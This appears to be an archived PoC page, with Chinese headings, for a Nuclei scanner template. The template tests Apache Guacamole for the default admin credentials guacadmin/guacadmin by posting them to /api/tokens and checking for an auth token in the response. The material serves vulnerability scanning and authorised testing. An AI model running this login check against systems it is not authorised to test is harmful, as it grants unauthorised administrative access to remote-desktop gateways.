---
title: 'guacamole-default-login: Guacamole Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Guacamole Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/guacamole/guacamole-default-login.yaml
biupoc_url: https://poc.biu.life/ti/rzSelgeitCTYYr682v13vtwnwrUacoD9rQOikjxA5IiKZLR2WM1xw8gCSAn-8qMnD8DyIqFKfON7WBQ
references:
- https://github.com/GhostWriters/DockSTARTer/issues/496
- https://sourceforge.net/p/guacamole/discussion/1110834/thread/f0249e64/
- https://guacamole.apache.org/doc/gug/configuring-guacamole.html
- https://s4e.io/tools/guacamole-default-login-scanner
- https://wiki.debian.org/Guacamole
- https://techoverflow.net/2021/07/10/what-is-the-default-username-password-for-guacamole/
- https://guacamole.apache.org/doc/0.8.3/gug/mysql-auth.html
- https://www.reddit.com/r/unRAID/comments/13aoivn/default_guacamole_username_and_password_the/
- https://guacamole.apache.org/doc/0.9.14/gug/configuring-guacamole.html
- https://vulners.com/openvas/OPENVAS:1361412562310117610
---

# guacamole-default-login: Guacamole Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rzSelgeitCTYYr682v13vtwnwrUacoD9rQOikjxA5IiKZLR2WM1xw8gCSAn-8qMnD8DyIqFKfON7WBQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Guacamole Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Guacamole default admin login credentials were detected.

## PoC

```yaml
id: guacamole-default-login

info:
  name: Guacamole Default Login
  author: r3dg33k
  severity: high
  description: Guacamole default admin login credentials were detected.
  reference:
    - https://wiki.debian.org/Guacamole#:~:text=You%20can%20now%20access%20the,password%20are%20both%20%22guacadmin%22
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: guacamole,default-login,vuln

http:
  - raw:
      - |
        POST /api/tokens HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{Hostname}}
        Referer: {{Hostname}}

        username={{username}}&password={{password}}

    payloads:
      username:
        - guacadmin
      password:
        - guacadmin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"username"'
          - '"authToken"'
          - '"guacadmin"'
        condition: and

      - type: word
        words:
          - 'application/json'
        part: header

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100b7e92db41c5e7d76773227a077fe113a0ed5964a84085b394a06dbf8bd54dd19022063c29d5bd23463a2c6a9ef8104631e7e46fcf5d60b19c4d97ca4b58d87acdfc1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_guacamole-default-login-guacamole-default-login.yaml`](../../pocs/2025/2025_guacamole-default-login-guacamole-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/guacamole/guacamole-default-login.yaml
- https://github.com/GhostWriters/DockSTARTer/issues/496
- https://sourceforge.net/p/guacamole/discussion/1110834/thread/f0249e64/
- https://guacamole.apache.org/doc/gug/configuring-guacamole.html
- https://s4e.io/tools/guacamole-default-login-scanner
- https://wiki.debian.org/Guacamole
- https://techoverflow.net/2021/07/10/what-is-the-default-username-password-for-guacamole/
- https://guacamole.apache.org/doc/0.8.3/gug/mysql-auth.html
- https://www.reddit.com/r/unRAID/comments/13aoivn/default_guacamole_username_and_password_the/
- https://guacamole.apache.org/doc/0.9.14/gug/configuring-guacamole.html
- https://vulners.com/openvas/OPENVAS:1361412562310117610
